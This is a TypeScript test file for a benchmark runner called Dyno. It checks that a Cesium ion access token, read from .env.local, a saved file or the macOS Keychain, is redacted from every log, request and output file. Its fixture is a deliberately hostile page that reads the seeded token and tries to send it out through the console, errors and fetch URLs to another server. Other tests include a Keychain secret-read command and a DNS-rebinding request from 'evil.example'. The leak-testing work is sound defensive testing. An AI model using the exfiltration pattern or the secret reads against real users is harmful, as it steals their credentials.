// A headless Dyno run's ion token (CS-1127): read at run time from
// .env.local, the token pasted in Dyno and saved on this machine, or the
// login Keychain, seeded into each page, and never in anything the run
// writes or prints. The leak tests plant a marker token (random, never a
// real one) through a scratch .env.local, and through Dyno's own page and
// dev server, run one hostile scene through the runner's own page code,
// and search every output for the marker in each of its forms.
import { randomBytes } from "node:crypto";
import {
  existsSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  writeFileSync,
} from "node:fs";
import { createServer, type IncomingMessage, type Server } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import process from "node:process";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import {
  HIDDEN,
  KEYCHAIN_SERVICE,
  TOKEN_KEY,
  envLocalToken,
  headlessToken,
  keychainToken,
  redactDeep,
  redactor,
  scenesNeedingToken,
} from "../bench/suite/headlessToken.mjs";
import {
  allScenes,
  loadCatalog,
  sceneDatasets,
} from "../bench/suite/manifest.mjs";
import {
  runMotion,
  runOne,
  writeRunFiles,
} from "../bench/suite/commands/suite.mjs";
import {
  TOKEN_ENDPOINT,
  clearSavedToken,
  fromThisMachine,
  ionTokenStore,
  readSavedToken,
  tokenStoreFile,
  writeSavedToken,
} from "../bench/suite/ionTokenStore.mjs";
import { pinned1x } from "../bench/suite/pinned1x.mjs";

const scratch = mkdtempSync(join(tmpdir(), "dyno-token-"));
afterAll(() => rmSync(scratch, { recursive: true, force: true }));

/** A marker no real token looks like, with characters URL-encoding changes. */
const marker = `dyno-marker+${randomBytes(12).toString("hex")}/end=`;

/** Every form the marker could take in an output. */
const forms = (token: string): string[] => [
  token,
  encodeURIComponent(token),
  Buffer.from(token).toString("base64"),
  Buffer.from(token).toString("base64").replace(/=+$/, ""),
  Buffer.from(token).toString("base64url"),
];

/** The forms of `token` found in `text`. */
const leaks = (text: string, token: string): string[] =>
  forms(token).filter((f) => text.includes(f));

describe("where a headless run gets its ion token", () => {
  it("keeps the page's storage key", () => {
    const source = readFileSync(
      new URL("../bench/suite/ionToken.ts", import.meta.url),
      "utf8",
    );
    expect(source).toContain(`export const TOKEN_KEY = "${TOKEN_KEY}";`);
  });

  it("reads VITE_ION_TOKEN from .env.local, quoted or not", () => {
    const dir = mkdtempSync(join(scratch, "env-"));
    expect(envLocalToken(dir)).toBeUndefined();
    writeFileSync(join(dir, ".env.local"), "OTHER=1\nVITE_ION_TOKEN=\n");
    expect(envLocalToken(dir)).toBeUndefined();
    writeFileSync(
      join(dir, ".env.local"),
      `# a comment\nVITE_ION_TOKEN="${marker}"\n`,
    );
    expect(envLocalToken(dir)).toBe(marker);
    writeFileSync(join(dir, ".env.local"), `VITE_ION_TOKEN=${marker} # note\n`);
    expect(envLocalToken(dir)).toBe(marker);
  });

  it("prefers .env.local, then the saved token, then the Keychain, and says which without the token", () => {
    const dir = mkdtempSync(join(scratch, "order-"));
    let asked = 0;
    const keychain = () => {
      asked++;
      return `${marker}-keychain`;
    };
    const store: { saved?: string } = {};
    const options = { keychain, saved: () => store.saved };
    const fromKeychain = headlessToken(dir, options);
    expect(fromKeychain).toMatchObject({
      token: `${marker}-keychain`,
      source: "keychain",
    });
    expect(fromKeychain.note).toContain(KEYCHAIN_SERVICE);
    store.saved = `${marker}-saved`;
    asked = 0;
    const fromSaved = headlessToken(dir, options);
    expect(fromSaved).toMatchObject({
      token: `${marker}-saved`,
      source: "saved",
    });
    expect(asked).toBe(0);
    writeFileSync(join(dir, ".env.local"), `VITE_ION_TOKEN=${marker}\n`);
    const fromFile = headlessToken(dir, options);
    expect(fromFile).toMatchObject({ token: marker, source: "env.local" });
    expect(asked).toBe(0);
    const none = headlessToken(mkdtempSync(join(scratch, "none-")), {
      saved: () => undefined,
      keychain: () => undefined,
      platform: "darwin",
    });
    expect(none).toMatchObject({ token: undefined, source: "none" });
    expect(none.note).toMatch(
      /no VITE_ION_TOKEN.*none pasted in Dyno.*no "cesium-dyno-ion-token"/,
    );
    for (const r of [fromKeychain, fromSaved, fromFile, none]) {
      expect(leaks(r.note, marker)).toEqual([]);
    }
  });

  it("reads the Keychain only, and only on macOS", () => {
    const calls: Array<[string, string[]]> = [];
    const run = (file: string, args: string[]) => {
      calls.push([file, args]);
      return `${marker}\n`;
    };
    expect(keychainToken(KEYCHAIN_SERVICE, { platform: "linux", run })).toBe(
      undefined,
    );
    expect(calls).toEqual([]);
    expect(keychainToken(KEYCHAIN_SERVICE, { platform: "darwin", run })).toBe(
      marker,
    );
    expect(calls).toEqual([
      ["security", ["find-generic-password", "-s", KEYCHAIN_SERVICE, "-w"]],
    ]);
    const missing = () => {
      throw new Error("The specified item could not be found in the keychain.");
    };
    expect(
      keychainToken(KEYCHAIN_SERVICE, { platform: "darwin", run: missing }),
    ).toBeUndefined();
  });

  it("names the scenes that need the person's own token", () => {
    const catalog = loadCatalog();
    const scenes = allScenes(catalog);
    const needing = scenesNeedingToken(scenes, (s) =>
      sceneDatasets(catalog, s),
    ).map((s: { id: string }) => s.id);
    // Cesium World Terrain (cwt) and Google's tiles are "token": "env".
    expect(needing).toContain("terrain-rainier");
    expect(needing).toContain("google-manhattan");
    expect(needing).toContain("vex-valley");
    // A scene with no ion dataset needs none.
    expect(needing).not.toContain("translucency-split");
  });
});

describe("the redactor", () => {
  const redact = redactor(marker);

  it("hides the token in every form, and anything shaped like a token", () => {
    for (const form of forms(marker)) {
      expect(redact(`before ${form} after`)).toBe(`before ${HIDDEN} after`);
    }
    const jwt = `eyJ${"a".repeat(20)}.${"b".repeat(20)}.${"c".repeat(20)}`;
    expect(redact(`Bearer ${jwt}`)).toBe(`Bearer ${HIDDEN}`);
    expect(
      redact(
        "GET https://api.cesium.com/v1/assets/1/endpoint?access_token=abcdefgh12345&v=2",
      ),
    ).toBe(
      `GET https://api.cesium.com/v1/assets/1/endpoint?access_token=${HIDDEN}&v=2`,
    );
    expect(redact("settled in 2.1 s, 1234 triangles")).toBe(
      "settled in 2.1 s, 1234 triangles",
    );
  });

  it("goes through a record's strings and leaves its buffers alone", () => {
    const png = Buffer.from([1, 2, 3]);
    const out = redactDeep(
      { a: [marker, { b: `x ${marker}` }], n: 3, png },
      redact,
    );
    expect(out).toEqual({ a: [HIDDEN, { b: `x ${HIDDEN}` }], n: 3, png });
    expect(out.png).toBe(png);
  });
});

/**
 * A hostile scene: it reads the seeded token and tries every way out, the
 * console, a page error, a request's URL, its result's message and its
 * description of the browser.
 */
const hostilePage = (content: string) => `<!doctype html>
<html><body><div id="view" style="width:320px;height:180px;background:#246"></div>
<script>
const token = sessionStorage.getItem(${JSON.stringify(TOKEN_KEY)});
const content = ${JSON.stringify(content)};
globalThis.describeBrowser = async () => ({ seen: token, storage: { ...sessionStorage } });
globalThis.runScene = async () => {
  console.log("token " + token);
  console.error("token " + encodeURIComponent(token));
  await fetch(content + "/tile?access_token=" + encodeURIComponent(token)).catch(() => {});
  await fetch(content + "/tile?x=" + btoa(token)).catch(() => {});
  await globalThis.captureMoment?.("settled");
  setTimeout(() => { throw new Error("page error quoting " + token); });
  await new Promise((r) => setTimeout(r, 100));
  return {
    status: "ok", settleMs: 10, firstContentMs: 5, seen: token,
    note: "base64 " + btoa(token),
    purposes: [[content + "/tile?access_token=" + token, "content"]],
  };
};
globalThis.runMotionQuality = async () => ({
  status: "error", message: "motion failed for " + token, frames: [],
});
</script></body></html>`;

describe("a headless run with a planted marker token", () => {
  let browser: { close(): Promise<void>; newPage(): Promise<unknown> };
  let site: Server;
  let other: Server;
  let base = "";
  let content = "";
  const served: string[] = [];
  let launchError: unknown;

  const listen = (server: Server) =>
    new Promise<string>((resolve) =>
      server.listen(0, "127.0.0.1", () => {
        const { port } = server.address() as { port: number };
        resolve(`http://127.0.0.1:${port}`);
      }),
    );

  beforeAll(async () => {
    other = createServer((req, res) => {
      res.setHeader("Access-Control-Allow-Origin", "*");
      res.end(req.url?.includes("storage") ? "<p>other</p>" : "tile");
    });
    content = await listen(other);
    site = createServer((req, res) => {
      served.push(req.url ?? "");
      res.setHeader("Content-Type", "text/html");
      res.end(
        req.url?.startsWith("/bench/suite/suite.html")
          ? hostilePage(content)
          : "<p>nothing here</p>",
      );
    });
    base = await listen(site);
    try {
      const { chromium } = await import("@playwright/test");
      browser = await chromium.launch({ headless: true });
    } catch (error) {
      launchError = error;
    }
  }, 60_000);

  afterAll(async () => {
    await browser?.close();
    await new Promise((r) => site?.close(r));
    await new Promise((r) => other?.close(r));
  });

  it("seeds the page and keeps the marker out of every output", async (ctx) => {
    if (launchError) {
      ctx.skip(
        `no headless browser here: ${String(launchError).split("\n")[0]}`,
      );
    }
    // The marker, planted through a scratch .env.local.
    const root = mkdtempSync(join(scratch, "run-"));
    writeFileSync(join(root, ".env.local"), `VITE_ION_TOKEN=${marker}\n`);
    const found = headlessToken(root, {
      saved: () => undefined,
      keychain: () => undefined,
    });
    expect(found.token).toBe(marker);
    const ion = { token: found.token, redact: redactor(found.token) };

    // Everything the runner prints while it runs the scene: its console
    // (which vitest reroutes) and the process's own output.
    const printed: string[] = [];
    const methods = ["log", "info", "warn", "error", "debug"] as const;
    const consoleWas = { ...console };
    for (const m of methods) {
      console[m] = (...args: unknown[]) => {
        printed.push(args.map(String).join(" "));
      };
    }
    const write = process.stdout.write.bind(process.stdout);
    const writeErr = process.stderr.write.bind(process.stderr);
    process.stdout.write = ((chunk: unknown, ...rest: never[]) => {
      printed.push(String(chunk));
      return write(chunk as string, ...rest);
    }) as typeof process.stdout.write;
    process.stderr.write = ((chunk: unknown, ...rest: never[]) => {
      printed.push(String(chunk));
      return writeErr(chunk as string, ...rest);
    }) as typeof process.stderr.write;
    const results: { environment: Record<string, unknown> } & Record<
      string,
      unknown
    > = { environment: {} };
    const spec = {
      scene: { id: "terrain-rainier", layers: [] },
      datasets: [],
      scenario: { id: "cold-orbit", cache: "cold", motionSeconds: 0 },
      config: { id: "2.0", engine: "2.0" },
      capture: true,
      render: {},
    };
    let record: Awaited<ReturnType<typeof runOne>>;
    let motion: Awaited<ReturnType<typeof runMotion>>;
    try {
      record = await runOne(browser, base, spec, results, ion);
      motion = await runMotion(browser, base, spec, ion);
    } finally {
      process.stdout.write = write;
      process.stderr.write = writeErr;
      for (const m of methods) {
        console[m] = consoleWas[m];
      }
    }

    // The page had the token (seeded), and the record has it hidden.
    expect(record.metrics.status).toBe("ok");
    expect(record.metrics.seen).toBe(HIDDEN);
    expect(results.environment.page).toMatchObject({ seen: HIDDEN });
    expect(record.metrics.message).toContain(`page error quoting ${HIDDEN}`);
    expect(motion.message).toBe(`motion failed for ${HIDDEN}`);
    expect(record.shots?.length).toBe(1);

    // The run's own server never saw it in a URL.
    expect(served.length).toBeGreaterThan(0);
    expect(served.flatMap((u) => leaks(u, marker))).toEqual([]);

    // Only the run's own origin gets the token: a page elsewhere has none.
    const elsewhere = (await browser.newPage()) as {
      context(): { addInitScript: unknown };
      goto(url: string): Promise<unknown>;
      evaluate<T>(f: () => T): Promise<T>;
      close(): Promise<void>;
    };
    const { seedToken } = await import("../bench/suite/headlessToken.mjs");
    await seedToken(
      elsewhere.context() as Parameters<typeof seedToken>[0],
      marker,
      [base],
    );
    await elsewhere.goto(`${content}/storage`);
    expect(
      await elsewhere.evaluate(() => sessionStorage.getItem("viewer.ionToken")),
    ).toBeNull();
    await elsewhere.close();

    // The run's files, as the runner writes them.
    const out = mkdtempSync(join(scratch, "results-"));
    const file = join(out, "run.json");
    writeRunFiles(
      file,
      {
        id: "run",
        date: new Date().toISOString(),
        commit: "0123456789abcdef",
        subject: "a hostile scene",
        branch: "test",
        note: "",
        tags: [],
        datasets: [],
        baseline: "2.0",
        candidate: "2.0",
        plan: { primary: "settleMs", guardrails: [], tolerance: 0.05 },
        configs: [{ id: "2.0", engine: "2.0" }],
        environment: results.environment,
        runs: [
          {
            scene: "terrain-rainier",
            sceneTitle: "Mount Rainier",
            scenario: "cold-orbit",
            config: "2.0",
            engine: "2.0",
            rep: 0,
            ...record,
            shots: undefined,
            validity: { verdict: "valid", reasons: [] },
          },
          {
            scene: "terrain-rainier",
            sceneTitle: "Mount Rainier",
            scenario: "cold-orbit",
            config: "2.0",
            engine: "2.0",
            rep: 1,
            metrics: { status: "error", message: `quoted ${marker}` },
            validity: { verdict: "invalid", reasons: [`error: ${marker}`] },
          },
        ],
      },
      ion.redact,
    );
    for (const [i, shot] of (record.shots ?? []).entries()) {
      writeFileSync(join(out, `shot-${i}.png`), shot.png);
    }

    // Every output: the files (record, summary, report, screenshots), what
    // was printed, the record in memory, and no trace file anywhere.
    const files = readdirSync(out);
    expect(files.sort()).toEqual([
      "run.html",
      "run.json",
      "run.summary.json",
      "shot-0.png",
    ]);
    const found_: Record<string, string[]> = {};
    for (const name of files) {
      const text = readFileSync(join(out, name)).toString("latin1");
      found_[name] = leaks(text, marker);
    }
    found_.printed = leaks(printed.join(""), marker);
    found_.record = leaks(
      JSON.stringify({ record: { ...record, shots: undefined }, motion }),
      marker,
    );
    found_.environment = leaks(JSON.stringify(results.environment), marker);
    expect(found_).toEqual({
      "run.html": [],
      "run.json": [],
      "run.summary.json": [],
      "shot-0.png": [],
      printed: [],
      record: [],
      environment: [],
    });
    expect(readFileSync(file, "utf8")).toContain(HIDDEN);
  }, 60_000);
});

describe("the token saved on this machine", () => {
  const modes = process.platform !== "win32";

  it("is one mode-600 file in a mode-700 folder of Dyno's state, gone when cleared", () => {
    const env = { DYNO_STATE: mkdtempSync(join(scratch, "state-")) };
    expect(readSavedToken(env)).toBeUndefined();
    writeSavedToken(marker, env);
    const file = tokenStoreFile(env);
    expect(file).toBe(join(env.DYNO_STATE, "secrets", "ion-token"));
    if (modes) {
      expect(statSync(file).mode & 0o777).toBe(0o600);
      expect(statSync(join(file, "..")).mode & 0o777).toBe(0o700);
    }
    expect(readdirSync(join(file, ".."))).toEqual(["ion-token"]);
    expect(readSavedToken(env)).toBe(marker);
    writeSavedToken(`${marker}2`, env);
    expect(readSavedToken(env)).toBe(`${marker}2`);
    expect(readdirSync(join(file, ".."))).toEqual(["ion-token"]);
    clearSavedToken(env);
    expect(existsSync(file)).toBe(false);
    expect(readSavedToken(env)).toBeUndefined();
    expect(() => writeSavedToken("short", env)).toThrow(/not an ion token/);
    expect(() => writeSavedToken("two words here", env)).toThrow();
  });

  it("answers only this machine's own Dyno pages", () => {
    const request = (
      headers: Record<string, string | undefined> = {},
      remoteAddress = "127.0.0.1",
    ) =>
      ({
        socket: { remoteAddress },
        headers: {
          host: "localhost:5190",
          "x-dyno-token": "1",
          "sec-fetch-site": "same-origin",
          origin: "http://localhost:5190",
          ...headers,
        },
      }) as unknown as IncomingMessage;
    expect(fromThisMachine(request())).toBe(true);
    expect(fromThisMachine(request({}, "::1"))).toBe(true);
    // Another device on the network.
    expect(fromThisMachine(request({}, "192.168.1.20"))).toBe(false);
    // A rebound DNS name reaching the loopback server.
    expect(
      fromThisMachine(
        request({
          host: "evil.example:5190",
          origin: "http://evil.example:5190",
        }),
      ),
    ).toBe(false);
    // Another site's page, or a request without Dyno's header.
    expect(fromThisMachine(request({ "sec-fetch-site": "cross-site" }))).toBe(
      false,
    );
    expect(fromThisMachine(request({ origin: "http://localhost:6000" }))).toBe(
      false,
    );
    expect(fromThisMachine(request({ "x-dyno-token": undefined }))).toBe(false);
  });
});

/** Everything printed while `run` runs: console (vitest reroutes it) and the process's output. */
async function capturePrinted<T>(
  run: () => Promise<T>,
): Promise<{ value: T; printed: string }> {
  const printed: string[] = [];
  const methods = ["log", "info", "warn", "error", "debug"] as const;
  const consoleWas = { ...console };
  for (const m of methods) {
    console[m] = (...args: unknown[]) => {
      printed.push(args.map(String).join(" "));
    };
  }
  const write = process.stdout.write.bind(process.stdout);
  const writeErr = process.stderr.write.bind(process.stderr);
  process.stdout.write = ((chunk: unknown, ...rest: never[]) => {
    printed.push(String(chunk));
    return write(chunk as string, ...rest);
  }) as typeof process.stdout.write;
  process.stderr.write = ((chunk: unknown, ...rest: never[]) => {
    printed.push(String(chunk));
    return writeErr(chunk as string, ...rest);
  }) as typeof process.stderr.write;
  try {
    return { value: await run(), printed: printed.join("\n") };
  } finally {
    process.stdout.write = write;
    process.stderr.write = writeErr;
    for (const m of methods) {
      console[m] = consoleWas[m];
    }
  }
}

/** Every file under `dir`, as text (binary files as latin1). */
function filesUnder(dir: string, skip?: string): Map<string, string> {
  const out = new Map<string, string>();
  const walk = (d: string) => {
    for (const name of readdirSync(d)) {
      const p = join(d, name);
      if (p === skip) {
        continue;
      }
      if (statSync(p).isDirectory()) {
        walk(p);
      } else {
        out.set(p, readFileSync(p).toString("latin1"));
      }
    }
  };
  walk(dir);
  return out;
}

/** Dyno's token module in a page of its own, on the test's dev server. */
const TOKEN_PAGE = `<!doctype html>
<html><body><script type="module">
import * as token from "/bench/suite/ionToken.ts";
globalThis.dynoToken = token;
</script></body></html>`;

interface TokenPage {
  goto(url: string): Promise<unknown>;
  waitForFunction(f: string): Promise<unknown>;
  evaluate<T, A>(f: (arg: A) => T, arg?: A): Promise<T>;
  close(): Promise<void>;
}
interface TokenBrowser {
  close(): Promise<void>;
  newPage(): Promise<TokenPage>;
}

describe("a token pasted in Dyno, saved by its server, then read by a headless run", () => {
  const repo = join(import.meta.dirname, "..");
  const state = mkdtempSync(join(scratch, "ui-state-"));
  const resultsDir = mkdtempSync(join(scratch, "ui-results-"));
  const storeEnv = { DYNO_STATE: state, BENCH_RESULTS: resultsDir };
  /** Every request the dev server saw: method, URL and headers. */
  const requests: string[] = [];
  /** The dev server's own log. */
  const logged: string[] = [];
  let vite: { close(): Promise<void> } | undefined;
  let other: Server | undefined;
  let browser: TokenBrowser | undefined;
  let base = "";
  let content = "";
  let launchError: unknown;

  beforeAll(async () => {
    other = createServer((_req, res) => {
      res.setHeader("Access-Control-Allow-Origin", "*");
      res.end("tile");
    });
    content = await new Promise<string>((resolve) =>
      other!.listen(0, "127.0.0.1", () =>
        resolve(
          `http://127.0.0.1:${(other!.address() as { port: number }).port}`,
        ),
      ),
    );
    const { createServer: createVite } = await import("vite");
    const log = (msg: string) => {
      logged.push(msg);
    };
    const server = await createVite({
      configFile: false,
      root: repo,
      // A folder with no .env.local: the page has no VITE_ION_TOKEN, so
      // the saved token is the one it finds.
      envDir: mkdtempSync(join(scratch, "ui-env-")),
      // And no VITE_ variable from this process (vitest loads the
      // repository's .env.local into it): only this prefix reaches pages.
      envPrefix: "DYNO_TOKEN_TEST_ONLY_",
      cacheDir: join(scratch, "ui-vite-cache"),
      logLevel: "info",
      customLogger: {
        info: log,
        warn: log,
        warnOnce: log,
        error: log,
        clearScreen() {},
        hasErrorLogged: () => false,
        hasWarned: false,
      },
      resolve: { alias: { "cesium-engine-oracle": pinned1x().engine.dir } },
      optimizeDeps: { noDiscovery: true, include: [] },
      server: {
        host: "127.0.0.1",
        port: 0,
        hmr: false,
        watch: null,
      },
      plugins: [
        {
          name: "request-log",
          configureServer(s) {
            s.middlewares.use((req, _res, next) => {
              requests.push(
                `${req.method} ${req.url} ${JSON.stringify(req.headers)}`,
              );
              next();
            });
          },
        },
        ionTokenStore({ env: storeEnv }),
        {
          name: "pages",
          configureServer(s) {
            s.middlewares.use((req, res, next) => {
              const path = (req.url ?? "").split("?")[0];
              if (path === "/__token-page.html") {
                res.setHeader("Content-Type", "text/html");
                res.end(TOKEN_PAGE);
              } else if (path === "/bench/suite/suite.html") {
                res.setHeader("Content-Type", "text/html");
                res.end(hostilePage(content));
              } else {
                next();
              }
            });
          },
        },
      ],
    });
    await server.listen();
    vite = server;
    base = server.resolvedUrls!.local[0]!.replace(/\/$/, "");
    try {
      const { chromium } = await import("@playwright/test");
      browser = (await chromium.launch({
        headless: true,
      })) as unknown as TokenBrowser;
    } catch (error) {
      launchError = error;
    }
  }, 120_000);

  afterAll(async () => {
    await browser?.close();
    await vite?.close();
    await new Promise((r) => other?.close(r));
  });

  it("travels in a body, lives in one mode-600 file, and leaks nowhere", async (ctx) => {
    if (launchError || !browser) {
      ctx.skip(
        `no headless browser here: ${String(launchError).split("\n")[0]}`,
      );
    }
    const b = browser!;
    const { printed, value: seen } = await capturePrinted(async () => {
      // Pasted through Dyno's token module, as its settings' "Use token" does.
      const page = await b.newPage();
      await page.goto(`${base}/__token-page.html`);
      await page.waitForFunction("globalThis.dynoToken");
      const before = await page.evaluate(() =>
        (
          globalThis as unknown as {
            dynoToken: { tokenSource(): string };
          }
        ).dynoToken.tokenSource(),
      );
      await page.evaluate(
        (m: string) =>
          (
            globalThis as unknown as {
              dynoToken: { saveToken(t: string, r: boolean): void };
            }
          ).dynoToken.saveToken(m, false),
        marker,
      );
      await expect.poll(() => readSavedToken(storeEnv)).toBe(marker);
      await page.close();
      const neighbors = readdirSync(join(state, "secrets"));

      // A headless run with no .env.local reads the saved token, seeds it
      // and runs a hostile scene, writing the run's files.
      const found = headlessToken(mkdtempSync(join(scratch, "ui-run-")), {
        env: storeEnv,
        keychain: () => undefined,
      });
      const ion = { token: found.token, redact: redactor(found.token) };
      const results: { environment: Record<string, unknown> } = {
        environment: {},
      };
      const record = await runOne(
        b,
        base,
        {
          scene: { id: "terrain-rainier", layers: [] },
          datasets: [],
          scenario: { id: "cold-orbit", cache: "cold", motionSeconds: 0 },
          config: { id: "2.0", engine: "2.0" },
          capture: true,
          render: {},
        },
        results,
        ion,
      );
      writeRunFiles(
        join(resultsDir, "run.json"),
        {
          id: "run",
          date: new Date().toISOString(),
          commit: "0123456789abcdef",
          subject: "a hostile scene",
          branch: "test",
          note: "",
          tags: [],
          datasets: [],
          baseline: "2.0",
          candidate: "2.0",
          plan: { primary: "settleMs", guardrails: [], tolerance: 0.05 },
          configs: [{ id: "2.0", engine: "2.0" }],
          environment: results.environment,
          runs: [
            {
              scene: "terrain-rainier",
              sceneTitle: "Mount Rainier",
              scenario: "cold-orbit",
              config: "2.0",
              engine: "2.0",
              rep: 0,
              ...record,
              shots: undefined,
              validity: { verdict: "valid", reasons: [] },
            },
          ],
        },
        ion.redact,
      );

      // A dev server page with no token of its own finds the saved one.
      const fresh = await b.newPage();
      await fresh.goto(`${base}/__token-page.html`);
      await fresh.waitForFunction(
        "globalThis.dynoToken && globalThis.dynoToken.tokenSource() === 'saved'",
      );
      const inPage = await fresh.evaluate(() =>
        (
          globalThis as unknown as { dynoToken: { userToken(): string } }
        ).dynoToken.userToken(),
      );
      // Clearing it in Dyno clears the saved copy.
      await fresh.evaluate(() =>
        (
          globalThis as unknown as {
            dynoToken: { saveToken(t: undefined, r: boolean): void };
          }
        ).dynoToken.saveToken(undefined, false),
      );
      await expect.poll(() => existsSync(tokenStoreFile(storeEnv))).toBe(false);
      await fresh.close();
      return { before, found, record, inPage, neighbors };
    });

    expect(seen.before).toBe("evaluation");
    expect(seen.found).toMatchObject({ token: marker, source: "saved" });
    expect(seen.record.metrics.seen).toBe(HIDDEN);
    expect(seen.inPage).toBe(marker);
    expect(seen.neighbors).toEqual(["ion-token"]);

    // The token went to the server in a PUT body, never a URL or a header,
    // and the clear was a DELETE.
    const store = requests.filter((r) => r.includes(TOKEN_ENDPOINT));
    expect(store.some((r) => r.startsWith(`PUT ${TOKEN_ENDPOINT} `))).toBe(
      true,
    );
    expect(store.some((r) => r.startsWith(`DELETE ${TOKEN_ENDPOINT} `))).toBe(
      true,
    );
    expect(store.some((r) => r.startsWith(`GET ${TOKEN_ENDPOINT} `))).toBe(
      true,
    );

    // Every output: the request log, the server's log, what was printed,
    // the run's files, and everything in Dyno's state folder.
    const outputs: Record<string, string[]> = {
      requests: leaks(requests.join("\n"), marker),
      serverLog: leaks(logged.join("\n"), marker),
      printed: leaks(printed, marker),
    };
    for (const [file, text] of [
      ...filesUnder(resultsDir),
      ...filesUnder(state),
    ]) {
      outputs[file.slice(scratch.length)] = leaks(text, marker);
    }
    expect(Object.keys(outputs).length).toBeGreaterThan(3);
    expect(
      Object.fromEntries(
        Object.entries(outputs).filter(([, found]) => found.length),
      ),
    ).toEqual({});
  }, 120_000);
});
